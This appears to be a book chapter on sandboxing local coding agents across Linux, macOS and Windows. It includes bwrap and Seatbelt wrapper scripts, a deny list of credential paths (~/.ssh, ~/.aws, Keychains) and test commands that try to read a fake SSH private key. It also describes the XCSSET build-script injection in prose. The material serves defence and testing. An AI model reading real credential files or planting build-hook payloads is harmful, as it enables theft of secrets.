The Job Object's capability list should be read semantically: `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` is the most elegant Kill Switch — the moment the main process closes its handle, the whole tree disappears, no orphans; `JOB_OBJECT_LIMIT_ACTIVE_PROCESS` caps the number of concurrent processes (blocks fork bombs); `ProcessMemoryLimit`/`JobMemoryLimit` cap memory; `ProcessTimeLimit` caps **total CPU time**, and `UIProcessLimits` only gives working-set floors and ceilings — that is, a Job Object **cannot cap utilization the way `CPUQuota=200%` does**, and that is its real gap versus cgroups v2. Beyond that, the `kLockdown` tier also blocks `SystemParametersInfo()` system-wide changes, desktop creation/switching, the clipboard, message broadcasts, global hooks, USER handles into foreign processes, and the global atom table. The alternate desktop solves a different problem: window messages are not constrained by security checks, and same-desktop means same security context (the root of "shatter attacks"), while cross-desktop messaging is not allowed — which is why Chromium creates a third desktop that is never made visible.

### 5.3.3 AppContainer / LPAC: Default Deny on Windows

A restricted token narrows *your identity*; an AppContainer *locks objects by default out* — the only shape on Windows that can express "if it isn't granted, you can't read it." The mechanism: `CreateAppContainerProfile()`/`DeriveAppContainerSidFromAppContainerName()` take the container name (lowercased), run it through SHA-256, and encode an AppContainer SID — `S-1-15-2-` followed by 8 sub-authority values derived from that name's hash; it is **not** a three-part concatenation of "machine hash / user hash / name hash," and the same name maps deterministically to the same SID on a given Windows version. An object's DACL must explicitly contain `ALL APPLICATION PACKAGES` (`S-1-15-2-1`) or that container's specific SID before access is even on the table; fine-grained rights are expressed with **capability SIDs**, where `DeriveCapabilitySidsFromName()` expands names like `internetClient`, `picturesLibrary`, and `runFullTrust` into SIDs under the `S-1-15-3-*` namespace (a different family from the `S-1-15-2-*` of AppContainer SIDs; e.g. `internetClient` = `S-1-15-3-1`). The kernel additionally applies extra object-namespace and handle restrictions to Low Box tokens. **The most useful side effect:** network checks are enforced only on Low Box tokens, and without the `INTERNET_CLIENT` capability there is no egress — Chromium's exact trick is to take an existing restricted token, add the Low Box attribute, grant zero capabilities, purely to take the network away.

LPAC (Less Privileged AppContainer, Windows 10 RS2+) tightens another notch: objects must explicitly carry `ALL RESTRICTED APPLICATION PACKAGES` (`S-1-15-2-2`) or the container's own SID to be accessible. System files have already had that ACE applied, but **your own executables and data files must have permissions added by hand with `icacls`, or the process cannot even load `chrome.exe`**; restricted capability names like `registryRead`, `lpacCom`, `lpacWebPlatform`, and `lpacClipboard` must be granted individually; and a container can derive a process-specific SID to protect just "this sandbox's own files." This route's strength and cost are both real: it is default-deny, but its policy correctness depends on ACLs physically present on disk — set once at install time, then out of sight.

| Mechanism | Can block path reads | Can block path writes | Can block network | Can limit resources / process tree | Needs admin | Granularity |
| --- | --- | --- | --- | --- | --- | --- |
| Restricted Token | ❌ | ✅ (writes zeroed / narrowed) | ❌ | ❌ | ❌ | identity (SIDs/privileges) |
| Integrity levels + UIPI | ❌ (reads up by default) | ✅ | ❌ | ❌ | ❌ | label |
| Job Object | ❌ | ❌ | ❌ | ✅ (process count / memory / total CPU time / close the handle and it kills) | ❌ | process tree |
| AppContainer / LPAC | ✅ (not granted = denied) | ✅ | ✅ (no `internetClient` = no network) | ❌ | ❌ | object ACL + capabilities |
| Windows Sandbox | ✅ (the whole guest) | ✅ | ✅ (`<Networking>` in `.wsb`) | ✅ | ✅ (Hyper-V features) | virtual machine |

### 5.3.4 Windows Sandbox: A Disposable Desktop

Windows Sandbox is a disposable desktop environment built on "lightweight Hyper-V + a dynamic base image": no ISO download; Dynamic Base Image composes a whole bootable image on the spot from the host's existing Windows files plus clean copies of a small number of mutable files (about a 30 MB compressed download before install, about 500 MB installed); memory is not statically reserved — when the host is under pressure it can be reclaimed much like process memory; the shared OS image means system binaries can share physical pages with the host (direct map); graphics go through a WDDM 2.5 virtual GPU, falling back to WARP software rendering when incompatible. It runs in its own lightweight utility virtual machine (a kernel isolation boundary), the internal user is `WDAGUtilityAccount`, and closing it discards everything. Configuration is `.wsb` XML (element names are case-sensitive; Microsoft's `wsb.xsd` is authoritative): `<vGPU>`, `<Networking>` (values `Enable`/`Disable`/`Default`), `<MappedFolders>`, `<LogonCommand>`, `<MemoryInMB>`.

Its significance and its limits for a local Agent are equally clear: the bar is Windows 10/11 Pro, Enterprise, or Education (Home is not supported), AMD64, virtualization enabled in the BIOS with the Hyper-V features turned on, and more than 4 GB of memory; **there is no persistence** — every cold start is a clean system, build caches and `node_modules` start from zero; and turning on `MappedFolders` hands host directories into the guest as writable — mapping your home directory means nothing was sandboxed at all. Engineering judgment: Windows Sandbox fits "execute one unknown installer/binary once and throw it away," not "iterate continuously on real builds in a real workspace."

## 5.4 A Cross-Platform Abstraction Layer: Capabilities, Mappings, and Degradation

The value of an abstraction layer lies not in "flattening differences" (they cannot be flattened) but in **making the differences explicit as types**: the caller must decide at authoring time "when this capability is unavailable, do I refuse to execute, or warn and continue." A shippable interface:

```rust
/// The policy intent for one execution: no platform-specific terms appear
pub struct SandboxSpec {
    pub workspace: PathBuf,            // the only writable workspace
    pub deny_read: Vec<PathBuf>,       // sensitive paths: ~/.ssh, ~/.aws, keychain dirs…
    pub deny_write_extra: Vec<PathBuf>,// additionally write-forbidden: build scripts, CI config, hooks
    pub network: NetworkPolicy,
    pub limits: Limits,
    pub env: EnvPolicy,                // Clean{allowlist} | Inherit{strip}
    pub fallback: Fallback,            // FailClosed (default) | Degrade{Vec<Lost>}
}

pub enum NetworkPolicy {
    Blocked,                                        // block everything
    ViaProxy { endpoint: SocketAddr,               // only allowed to connect to the local proxy;
               allow_names: Vec<String> },          // the domain allowlist is delegated to the proxy (Chapter 15)
    Open,                                           // explicitly give up network control, must be reported
}

pub struct Limits { pub mem: Option<ByteSize>, pub procs: Option<u32>,
                    pub cpu_pct: Option<NonZeroU8>, pub wall_time: Option<Duration> }

/// The backend does two things only: compile the spec into this platform's mechanisms, and report honestly what was lost
pub trait Backend {
    fn plan(&self, spec: &SandboxSpec) -> Result<LaunchPlan>;      // produces argv/env/profile
    fn capabilities(&self) -> CapabilitySet;                       // capability probe, validated at wiring time
    fn reap(&self, h: &ChildHandle);                               // Kill Switch: kill the whole tree
}
```

`Fallback::FailClosed` is the single most important line in this design: **if the capability probe fails, refuse to execute the untrusted command rather than quietly running it as a bare process.** Silent degradation ("it does not take effect on this machine, but we keep running anyway") is the most dangerous defect this class of product can have, full stop.

| Abstract capability | Linux (bwrap + Landlock) | macOS (dynamically generated SBPL) | Windows (restricted token + AppContainer + Job) |
| --- | --- | --- | --- |
| Workspace writable, everything else read-only | ✅ `--ro-bind / /` + `--bind` the workspace | ⚠️ a single `(deny file-write-create (require-not (subpath W)))`, blocks new file creation only | ⚠️ AppContainer default-deny + `icacls` workspace ACEs (ACLs must be pre-provisioned) |
| Mask `~/.ssh` and other sensitive paths | ✅ covered with `--tmpfs`, reports `ENOENT` (does not leak existence) | ✅ per-path `deny file-read* regex`, reports `EPERM` (leaks existence) | ❌ DAC is grant-style and restricted tokens do not block reads; must go AppContainer with no ACE granted, or modify the object ACL directly |
| Egress funneling | ✅ `--unshare-net` blocks all; the Landlock TCP ABI can limit ports; user-space stack (Chapter 15) | ✅ verified in practice: `(deny network* (require-not (remote tcp "localhost:8080")))` — only the proxy port reachable | ✅ AppContainer without `internetClient` = no egress (loopback needs a `CheckNetIsolation` exemption) |
| Memory / process-count limits | ✅ cgroups v2 (`systemd-run --user`) | ❌ only `setrlimit`, does not cover the process tree | ✅ Job Object (memory cap, `ACTIVE_PROCESS`) |
| CPU utilization cap | ✅ `CPUQuota` | ❌ | ⚠️ only total CPU time and working set, no utilization cap |
| Process-tree kill switch | ✅ pid-namespace init + `--die-with-parent` | ⚠️ manual `setpgid` + `kill(-pgid)` | ✅ `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE` (the cleanest) |
| Terminal-injection protection (TIOCSTI class) | ✅ `--new-session` | ⚠️ manual `setsid`/detach from tty | ✅ separate desktop / window station |
| Syscall allowlist | ✅ `--seccomp FD` (see Chapter 4) | ❌ | ⚠️ mitigations only (win32k disabled, CIG, no dynamic code), not an allowlist |
| No root / no admin | ✅ (needs unprivileged userns available) | ✅ | ✅ (Windows Sandbox excepted) |

The three degradation facts must appear in the product itself, not be hidden in implementation details:

1. **Sensitive-path masking has different semantics on Windows.** Either pre-apply AppContainer ACLs to workspace/system directories (an install-time action, scattered on disk and hard to audit), or give up this capability and state plainly "on Windows, read isolation depends on the current state of object ACLs." Inside the abstraction layer, `deny_read` on the Windows backend either maps into an AppContainer grant set or goes onto the `Fallback::Degrade` list — you may not pretend it is equivalent.
2. **Limits are a structural hole on macOS.** No Job Object, no cgroups; `setrlimit` covers a single process only; all you can do is have the main process `wait` itself + sample periodically + `kill(-pgid)`, and treat `wall_time` as the primary guardrail.
3. **`workspace writable` decreases in strength across the three platforms, in order**: on Linux it is filesystem-view level (no other mount points to reach), on macOS path-name matching (by name), on Windows ACL-preset level (disk state). Any marketing claim that "we restrict to the workspace on all three platforms" is quietly swapping those three out.

**The right way to funnel egress** (and this chapter's setup for Chapter 15): do not expect the sandbox itself to implement a domain allowlist. The pattern is to let the sandboxed process connect only to `127.0.0.1:PORT` (on Linux: `--share-net` + `iptables`/a user-space stack; on macOS: the SBPL rule verified above; on Windows: an exemption covering the proxy port only), and put the domain allowlist, TLS SNI auditing, and credential injection (Placeholder Tokens) into that local proxy — the policy concentrates in one place, the three platforms' behavior becomes immediately identical, and an audit trail falls out for free. In the real world, this entire assembly (workspace writable + sensitive directories masked + egress funneled through a proxy + dynamic profile generation) is the current publicly common practice of local coding Agent sandboxes; they differ in the details, not in direction.

```d2
# Cross-platform capability probe and fallback
direction: down

S: SandboxSpec
P: Capability probe {shape: diamond}

L: bwrap argv assembly
M: SBPL dynamic generation
W: Restricted token + IL
X: FailClosed\nrefuse to execute {
  style.stroke: "#DC2626"
  style.stroke-width: 2
}

R: LaunchPlan
PR: Process launch\nreap handle

S -> P
P -> L: Linux
P -> M: macOS
P -> W: Windows
P -> X: Probe failed
L -> R
M -> R
W -> R
R -> PR
```

One lesson from Chromium must land in the interface: process launch often needs "assemble with a wider identity first, then downgrade permanently" (`LowerToken()`), so `LaunchPlan` should carry an explicit list of "handles/descriptors that must be closed before the tightening" — otherwise you personally build an escape channel.

## 5.5 Hands-On: Wrappers for Two Platforms

Both scripts implement the same policy intent: **the current directory is writable; home-directory credentials are unreadable; system directories are read-only; the network is allowed by default but can be funneled to a local proxy with one flag.** Target environments: Linux 5.13+ with bubblewrap 0.8+ (the scripts use `--disable-userns`, added only in 0.8.0 — the older 0.6/0.7 error out on the unknown flag; `sudo apt install bubblewrap`, run as non-root); macOS 12+ (tested on macOS 26 / Apple Silicon, non-root).

### 5.5.1 Linux: `linux_sandbox.sh`

```bash
#!/usr/bin/env bash
# linux_sandbox.sh — use bwrap to put a command into a sandbox: "workspace writable, home credentials invisible"
# Target: Linux 5.13+, bubblewrap >= 0.8 (the script uses --disable-userns, added only in 0.8.0); runs unprivileged
set -euo pipefail

usage() {
  cat >&2 <<'USAGE'
Usage: linux_sandbox.sh [-n] [-a PATH] -- <command> [args...]
  -n        disable network (default: share the host network so dependencies can download)
  -a PATH   additionally mask one path (repeatable)
USAGE
  exit 2
}

command -v bwrap >/dev/null || { echo "bubblewrap not installed" >&2; exit 1; }
# Capability self-check: actually run one minimal bwrap smoke probe; hard-fail if unavailable, never silently degrade.
# Reading kernel.unprivileged_userns_clone alone is not enough: on many kernels it does not even exist, and it
# misses Ubuntu 23.10/24.04's kernel.apparmor_restrict_unprivileged_userns=1.
# Launching bwrap once directly covers both failure modes: "kernel toggle off" and "AppArmor profile missing".
if ! bwrap --unshare-user --ro-bind / / true >/dev/null 2>&1; then
  echo "Unprivileged user namespaces unavailable (kernel toggle off or AppArmor profile missing); cannot establish the sandbox" >&2; exit 1
fi

NO_NET=0; EXTRA=()
while getopts ":na:" opt; do
  case "$opt" in
    n) NO_NET=1 ;;
    a) EXTRA+=("$OPTARG") ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
[[ $# -gt 0 ]] || usage

WORKDIR="$(pwd -P)"                 # symlinks must be resolved, consistent with the workspace bind
HOME_DIR="${HOME:?HOME is not set}"
SB_HOME="$WORKDIR/.sandbox-home"
mkdir -p "$SB_HOME"

# The whole home directory is already covered by a tmpfs; here we only add masks outside it
MASK=(/root)
[[ ${#EXTRA[@]} -gt 0 ]] && MASK+=("${EXTRA[@]}")

BWRAP=(bwrap
  # ---- filesystem view ----
  --ro-bind / /                     # the entire root read-only: /usr /lib /etc just work
  --dev /dev --proc /proc           # fresh devtmpfs and procfs
  --tmpfs /tmp --tmpfs /var/tmp
  --tmpfs "$HOME_DIR"               # home covered by an empty tmpfs: ~/.ssh simply "does not exist"
  --bind "$WORKDIR" "$WORKDIR"      # the only writable area; must come after the tmpfs above
  # ---- namespaces ----
  --unshare-all --unshare-user      # the user namespace is the key to no root
  --disable-userns                  # no extra user namespaces inside the sandbox to rearrange the filesystem
  --hostname sandbox
  # ---- process behavior ----
  --new-session                     # setsid: blocks TIOCSTI keystroke injection into the user's terminal
  --die-with-parent                 # kill switch: parent dies, the whole tree gets SIGKILL
  # ---- environment ----
  --clearenv
  --setenv HOME "$SB_HOME"          # tool caches land in the workspace, not the real home directory
  --setenv PATH "$PATH"
  --setenv TMPDIR /tmp
  --setenv LANG C.UTF-8
  --chdir "$WORKDIR"
)
[[ "$NO_NET" -eq 0 ]] && BWRAP+=(--share-net)   # keep the network by default (dependency downloads)

for p in "${MASK[@]}"; do
  [[ -e "$p" ]] || continue
  if [[ -d "$p" ]]; then BWRAP+=(--tmpfs "$p")
  else BWRAP+=(--ro-bind /dev/null "$p"); fi
done

exec "${BWRAP[@]}" "$@"
```

### 5.5.2 macOS: `macos_sandbox.sh`

```bash
#!/usr/bin/env bash
# macos_sandbox.sh — generate a Seatbelt profile for one command on the fly and execute inside it
# Target: macOS 12+ (this script was tested on macOS 26 / Apple Silicon); no root needed
set -euo pipefail

usage() {
  cat >&2 <<'USAGE'
Usage: macos_sandbox.sh [-n] [-p PORT] [-w] [-a PATH] -- <command> [args...]
  -n          deny all network access
  -p PORT     allow connections to 127.0.0.1:PORT only (egress funnel to a local proxy; implies -n)
  -w          strict writes: forbid creating any new file outside the workspace
  -a PATH     append one masked path (repeatable)
USAGE
  exit 2
}

DENY_NET=0; PROXY_PORT=""; STRICT_WRITE=0; EXTRA=()
while getopts ":np:wa:" opt; do
  case "$opt" in
    n) DENY_NET=1 ;;
    p) PROXY_PORT="$OPTARG"; DENY_NET=1 ;;
    w) STRICT_WRITE=1 ;;
    a) EXTRA+=("$OPTARG") ;;
    *) usage ;;
  esac
done
shift $((OPTIND - 1))
[[ $# -gt 0 ]] || usage

# Seatbelt compares paths after symlink resolution, so pwd -P is mandatory here
WORKDIR="$(pwd -P)"
HOME_DIR="${HOME:?HOME is not set}"
SBP="$(mktemp -t agent-sb)"; trap 'rm -f "$SBP"' EXIT

SENSITIVE=(
  "$HOME_DIR/.ssh"            "$HOME_DIR/.aws"      "$HOME_DIR/.gnupg"
  "$HOME_DIR/.kube"           "$HOME_DIR/.docker"   "$HOME_DIR/.netrc"
  "$HOME_DIR/.git-credentials" "$HOME_DIR/.config/gh"
  "$HOME_DIR/.config/gcloud"  "$HOME_DIR/.azure"
  "$HOME_DIR/Library/Keychains"
)
[[ ${#EXTRA[@]} -gt 0 ]] && SENSITIVE+=("${EXTRA[@]}")

# The path may not exist yet (the Agent may create ~/.config/gh itself); resolve only the deepest existing ancestor
real_partial() {
  local p="$1" rest="" resolved
  while [[ ! -e "$p" && "$p" != "/" ]]; do
    rest="/$(basename "$p")$rest"; p="$(dirname "$p")"
  done
  if resolved="$(cd "$p" 2>/dev/null && pwd -P)"; then printf '%s%s' "$resolved" "$rest"
  else printf '%s' "${1%/}"; fi
}

# Absolute path -> SBPL regex: ^<path>(/|$), covering the whole subtree
sb_regex() {
  local p; p="$(real_partial "$1")"; p="${p%/}"
  # Escape all regex metacharacters: escaping only . means + * [ ( { $ in a path get interpreted as
  # patterns, so real paths fail to match and the deny silently no-ops (or matches the wrong subtree).
  p="$(printf '%s' "$p" | sed 's/[][\\.^$*+?(){}|]/\\&/g')"
  printf '^%s(/|$)' "$p"
}

{
  # Skeleton: default allow. An allowlist skeleton on macOS needs passes for process-exec/file-map-*/a large
  # number of mach-lookups before the toolchain runs, so local-Agent practice uses "default allow + surgical denies."
  printf '(version 1)\n(allow default)\n\n'
  # Key: SENSITIVE is already resolved to canonical absolute paths by real_partial — the MAC compares
  # paths after symlink resolution; non-canonical paths like /etc and /tmp silently fail to match (see
  # 5.2.1). Under canonical paths, subpath/regex/require-any all trigger deny; we use regex uniformly here.
  for p in "${SENSITIVE[@]}"; do
    r="$(sb_regex "$p")"
    printf '(deny file-read*  (regex #"%s"))\n' "$r"
    printf '(deny file-write* (regex #"%s"))\n' "$r"
  done
  if (( STRICT_WRITE )); then
    # deny create only: existing nodes like /dev/null stay writable, the toolchain does not collapse
    printf '\n(deny file-write-create (require-not (subpath "%s")))\n' "$WORKDIR"
  fi
  if (( DENY_NET )); then
    if [[ -n "$PROXY_PORT" ]]; then
      printf '\n(deny network* (require-not (remote tcp "localhost:%s")))\n' "$PROXY_PORT"
    else
      printf '\n(deny network*)\n'
    fi
  fi
} > "$SBP"

[[ -n "${SANDBOX_DEBUG:-}" ]] && { echo "--- profile ---" >&2; cat "$SBP" >&2; }

rc=0; sandbox-exec -f "$SBP" "$@" || rc=$?
exit "$rc"
```

### 5.5.3 Verification: One Assertion Set, Two Platforms

A set of assertions — not eyeballing — is the real test of a sandbox implementation (and the only defense line against the syntax traps from 5.2.1). First set up a fake home directory and project:

```bash
# Works on Linux and macOS alike; uses a fake HOME — never experiment with your real credentials
rm -rf /tmp/sbxtest && mkdir -p /tmp/sbxtest/home/.ssh /tmp/sbxtest/proj/src
printf 'PRIVKEY\n' > /tmp/sbxtest/home/.ssh/id_ed25519
printf 'int main(){return 0;}\n' > /tmp/sbxtest/proj/src/main.c
export HOME=/tmp/sbxtest/home; cd /tmp/sbxtest/proj
```

| # | Assertion (command) | Linux expectation | macOS expectation |
| --- | --- | --- | --- |
| 1 | `cat ~/.ssh/id_ed25519` | `No such file or directory` | `Operation not permitted` |
| 2 | `ls ~/.ssh` | `No such file or directory` (the whole home directory is covered by tmpfs, so `~/.ssh` does not exist) | `Operation not permitted` |
| 3 | `cat src/main.c` | source printed successfully | source printed successfully |
| 4 | `echo hi > built.txt` | succeeds | succeeds |
| 5 | `cc -c src/main.c -o main.o` | succeeds | succeeds |
| 6 | `echo hi > /dev/null` | succeeds | succeeds |
| 7 | `echo x \| tee /etc/hosts` | `Read-only file system` | (needs `-w`) `Operation not permitted` |
| 8 | `curl -m 3 http://example.com` after `-n` | fails (no route in the network namespace) | `rc=6` (DNS itself is denied) |
| 9 | `curl http://127.0.0.1:8080/` after `-p 8080` (needs `nc -l 127.0.0.1 8080` running first) | needs a self-built proxy, see Chapter 15 | `rc=0` |

Measured output on macOS (macOS 26 / Apple Silicon, every line passing):

```console
$ ../macos_sandbox.sh cat /tmp/sbxtest/home/.ssh/id_ed25519
cat: /tmp/sbxtest/home/.ssh/id_ed25519: Operation not permitted
$ ../macos_sandbox.sh ls /tmp/sbxtest/home/.ssh
ls: /tmp/sbxtest/home/.ssh: Operation not permitted
$ ../macos_sandbox.sh sh -c 'cc -c src/main.c -o main.o && echo OK'
OK
$ ../macos_sandbox.sh -w sh -c 'echo x > /tmp/sbxtest/home/x2'
sh: /tmp/sbxtest/home/x2: Operation not permitted
$ ../macos_sandbox.sh -w sh -c 'cc -c src/main.c -o /tmp/sbxtest/outside.o'
clang: error: unable to open output file '/tmp/sbxtest/outside.o':
         'Operation not permitted'
$ ../macos_sandbox.sh -n curl -s -o /dev/null -m 3 http://example.com; echo rc=$?
rc=6
$ ../macos_sandbox.sh -p 8080 curl -s -o /dev/null -m 3 http://127.0.0.1:8080/; echo rc=$?
rc=0
```

The key differing output on Linux (a typical shape under bwrap 0.13.1 / a Linux 6.8-class environment):

```console
$ ../linux_sandbox.sh cat /tmp/sbxtest/home/.ssh/id_ed25519
cat: /tmp/sbxtest/home/.ssh/id_ed25519: No such file or directory
$ ../linux_sandbox.sh sh -c 'echo x | tee /etc/hosts >/dev/null'
tee: /etc/hosts: Read-only file system
$ ../linux_sandbox.sh sh -c 'echo hi > built.txt && ls built.txt'
built.txt
```

Three observations: **(a)** the `ENOENT` vs `EPERM` of assertion 1 is precisely the semantic difference from 5.2.2 — the tests must assert each one separately and must not just assert "it fails"; **(b)** assertion 5 (compilation) is the one a sandbox is most likely to fail — `-w` strict mode on macOS will also deny `cc`'s temporary files under `/var/folders/…`, because libSystem's `confstr(_CS_DARWIN_USER_TEMP_DIR)` ignores the `TMPDIR` environment variable, so confining the temp directory cannot rely on environment variables alone; **(c)** for assertion 9 to truly land on Linux, `--share-net` must be replaced with a user-space network stack or a host-side proxy — the subject of Chapter 15.

## 5.6 Incident Retrospectives: The Paths You Can Write Are the Execution Entry Points

### Case 1: XCSSET — Writing Malicious Code into the Build Script (2020–present, public)

**Timeline**: Trend Micro disclosed XCSSET in June–July 2020; subsequent tracking reports by Microsoft and Trend Micro in 2021 and 2025 documented variants that adapted to macOS 11/Apple Silicon, changed the injection method, and added obfuscation and persistence techniques.

**Mechanism**: it does not attack the operating system; it attacks **the trust boundary of the developer toolchain**. The sample scans the user's directories for `.xcodeproj` bundles, rewrites the `project.pbxproj` inside them to inject its own execution into the build phase (later variants were documented using three injection paths: modifying the build rule, modifying the build target, and a force-policy style injection), and simultaneously rewrites CocoaPods' integration script (`target_integrator.rb` and friends). The effect: **every time the developer presses the Build button, the malicious code executes once more, as the developer's own identity, entirely outside any sandbox.** MITRE ATT&CK files this class of behavior under S0658 and T1195.001 (Supply Chain Compromise: Compromise Software Dependencies and Development Tools).

**Root cause**: on a development machine, the gap between "write a build configuration file" and "execute arbitrary code" is a single build the user launches themselves. XCSSET does not even need to escape any sandbox.

**Isomorphism with a local Agent**: exactly this is what a Coding Agent does — it reads `package.json`, edits `project.pbxproj`, writes `Makefile`s, touches `.git/hooks/`, edits CI configuration. A hole appears in this chapter's sandbox that no amount of mechanism can close: the `postinstall.sh` the Agent writes inside the sandbox will, the next time, be executed by **the user's shell (outside the sandbox)**. This is sandbox escape in its persistent form — not bypassing the policy, but causing the policy to lapse at the next moment. Engineering offers only two mitigations: put "build-entry files" (`package.json` scripts, `project.pbxproj`, `*.xcscheme`, `Makefile`, `.git/hooks/*`, CI workflows, `setup.py`/`pyproject.toml` entry points, `Pods` integration scripts) on a **diff-must-be-human-confirmed** list (writes are allowed, but changes are displayed and gated); or put these paths directly into `deny_write_extra`. This constraint also explains why `deny_write_extra` exists alongside `workspace` in 5.4 — a writable workspace does not mean all paths inside the workspace are equivalent.

### Case 2: A Logic Flaw in a Seatbelt Profile — CVE-2020-9772 (macOS Catalina 10.15.4, 2020-03-24)

Apple's original description of this entry in the 10.15.4 security content reads: component **Accounts**, impact "A sandboxed process may be able to circumvent sandbox restrictions," cause "A logic issue was addressed with improved restrictions," credited to Allison Husain of UC Berkeley. Systematic research in the same direction around the same period (e.g. *State of the Sandbox* at WPES 2019, DOI 10.1145/3338498.3358654; and public work around 2021 on sandbox bypasses and TCC bypasses) reaches the same conclusion: macOS sandbox bypasses rarely come from kernel memory corruption; more often they come from **the policy logic itself** — an overly broad `mach-lookup`, requests that can be run on the sandbox's behalf by an unsandboxed helper process (Confused Deputy), and paths the profile author never thought of.

**Root-cause classification**: this is the formal version of the empirical conclusion from 5.2.1 — SBPL is a language with no public documentation and no official support; the combined semantics of allow/deny with filter forms carry no public commitment; and defects like "the rule is written but never executed" are discoverable only through external assertions against a closed-source policy engine.

**Fix and lessons**: Apple fixed this entry by tightening restrictions, and third-party implementations have no way to verify the internal changes. The transferable lessons are three: **(1)** prefer the allowlist (`deny default`), because it turns "behavior you did not anticipate" into a visibly failing default, while a denylist turns it into a silently allowed one; **(2)** treat the profile as tested code — the assertion table in 5.5.3 is exactly this class of product's regression suite, and it must be re-run on every major OS version bump; **(3)** policy only covers "the paths you thought of," so defense in depth is not optional: egress funneling + human confirmation of writes + host-side ESF auditing (see Chapter 18).

An equivalent Windows lesson in passing: in CVE-2020-12388, Firefox's content-process restricted token set the token's **default DACL** too permissively, so processes inside the sandbox could create objects that could be abused to obtain capabilities outside the sandbox (Project Zero has the full analysis; the same class of problem also appeared in Chrome's GPU process). In any restricted-token design, "the default DACL on objects the process creates" is a knob that must be explicitly tightened — Chromium's documentation deliberately locks the default DACL and distinguishes the initial token from the lockdown token precisely for this reason.

## Architecture Trade-offs and Selection Guidance

| Tier (local, weakest to strongest) | Mechanism mix | Cold start | Needs privilege | Stops whom | When **not** to use it |
| --- | --- | --- | --- | --- | --- |
| Process limits only | `setrlimit` / Job Object (resources only) | ~0 | ❌ | runaway fork bombs and memory blowups | against any intentional attacker |
| View + identity | bwrap (Linux) / Seatbelt deny set (macOS) / restricted token + IL + Job (Windows) | milliseconds | ❌ | home-directory credentials, system-file writes, terminal injection | untrusted code that persists long-term or reuses state across turns |
| View + egress funneling | previous tier + a local proxy for domain allowlisting and credential injection (Chapter 15) | milliseconds (proxy resident) | ❌ | all of the above + the main data-exfiltration channel | when you cannot tolerate proxy failure (the proxy is a single point) |
| Default-deny object model | AppContainer/LPAC (Win), full Landlock policy (Linux) | milliseconds | ❌ | everything not explicitly granted | run-on-install scenarios where ACLs cannot be pre-provisioned |
| Strong-isolation fallback | Virtualization.framework/vfkit, Windows Sandbox | seconds | ✅ (Win needs Hyper-V features) | targeted 0days against your product | when you need low-latency filesystem sharing and high-frequency iterative builds |

Four explicit conclusions:

1. **On Linux, default to bwrap — but bring three things yourself**: cgroups v2 limits, a seccomp policy (Chapter 4), and `--disable-userns` plus `--new-session`. A bare `bwrap --ro-bind / /` is a clean filesystem view, not a sandbox.
2. **On macOS, accept the "default allow + surgical denies" reality, and treat the network as the primary gate.** The allowlist skeleton is worth pursuing as a long-term goal (it exposes the toolchain's implicit dependencies), but do not bet default usability on it. Deny rules must be tested one by one — do not trust intuition.
3. **On Windows, "restricted token + Job Object" is nearly only a resource and process-tree backstop**; if you genuinely want "if it isn't granted, you can't read it," you must go AppContainer/LPAC, at the cost of pre-provisioning ACLs for your executables and data files. To run one-shot untrusted binaries, choose Windows Sandbox and accept no persistence.
4. **Fail closed when a capability is missing.** Every cross-platform sandbox abstraction needs `Fallback::FailClosed` as its default value, and its startup self-check must print the platform's deficiencies to the user. Half of a local sandbox's value is technical; the other half is a promise: the user must know exactly what blocked this particular execution.

## Chapter Summary

- The three hard constraints of a local sandbox (no root, must reach the network to fetch dependencies, home-directory credentials unreadable) guarantee it cannot be a shrunken copy of the server-side design: everything usable must be a mechanism on the unprivileged path.
- Linux's answer is **the user namespace replacing SUID**: bwrap `pivot_root`s inside it, covers paths with `--tmpfs`, detaches the terminal with `--new-session`, and acts as a Kill Switch with `--die-with-parent`; it does not handle syscalls or resources — that is seccomp's and cgroups' job. nsjail (config-driven one-shot sandboxes), Firejail (desktop application profiles), and Sandlock (declarative Landlock + seccomp + supervisor policy) are three different wrapper philosophies.
- macOS has only Seatbelt: SBPL has no official documentation and no resource-limit primitives; under an `allow default` skeleton, a deny rule only fires when it hits the canonical path after symlink resolution (tested: on canonical paths subpath/regex/require-any all work; non-canonical paths like `/etc` and `/tmp` silently fail to match); under the hood, TrustedBSD MAC judges by **name** on vnode/IPC hooks; App Sandbox/entitlements serve packaged applications, TCC is a consent gate orthogonal to sandboxing, Endpoint Security handles auditing and blocking, and Virtualization.framework is the only strong-isolation fallback.
- Windows stacks layer upon layer: restricted tokens make writing hard; integrity levels police the write direction (not the read direction); the Job Object is the only clean process-tree primitive (`KILL_ON_JOB_CLOSE`); AppContainer/LPAC is what provides default deny and a capability-style network switch; Windows Sandbox trades a dynamic base image for a disposable desktop.
- The point of the abstraction layer is to turn incommensurability into explicit types: `deny_read` is `ENOENT` on Linux, `EPERM` on macOS, and possibly inexpressible on Windows; limits are a structural hole on macOS; therefore `Fallback::FailClosed` must be the default value.
- The two real incidents point at the same thing: **the build entry points an Agent can write are its execution entry points** (XCSSET), and **the policy engine itself will have flaws** (CVE-2020-9772) — so an assertion suite and human confirmation are not optional steps but part of the sandbox itself: beyond Containment you need a floor of Proof.

Next chapter preview: pull the lens from local back to the server. Chapter 6 takes apart the most widely circulated misconception — "we used containers, so we are safe": to the host kernel, a process in a standard container is still just an ordinary process; the default values of a few security fields in `config.json` are enough to make the isolation a mirage; and `runc`'s CVE-2024-21626 will show how one file descriptor left open hands over the entire host filesystem.

## Further Reading

- **The `bwrap(1)` man page** — the only authoritative source of flag semantics; read carefully the expansion of `--unshare-all`, the implementation of `--disable-userns`, the `--new-session` warnings about TIOCSTI/CVE-2017-5226, and the very attitude revealed by the existence of the `--not-a-security-boundary` flag.
- **Chromium's `docs/design/sandbox.md`** — the best engineering documentation of the Windows sandbox anywhere: the four-mechanism combination, the SID/privilege inventory of the harshest token, the `TokenLevel`/`JobLevel` ladders, the separate desktop and shatter attacks, `LowerToken()`'s handle warning, and AppContainer/LPAC's capability SIDs and `icacls` pre-provisioning requirements.
- **Microsoft Learn, "Windows Sandbox architecture"** — the dynamic base image, direct-map memory sharing, and the WDDM/WARP trade-offs; it explains why it is both a real virtual machine and yet lighter than a traditional VM.
- **Apple, "About the security content of macOS Catalina 10.15.4"** — the official wording of the CVE-2020-9772 entry; read it together with the Sandbox/Kernel entries of adjacent versions to feel how a "logic issue" manifests in Apple's advisories.
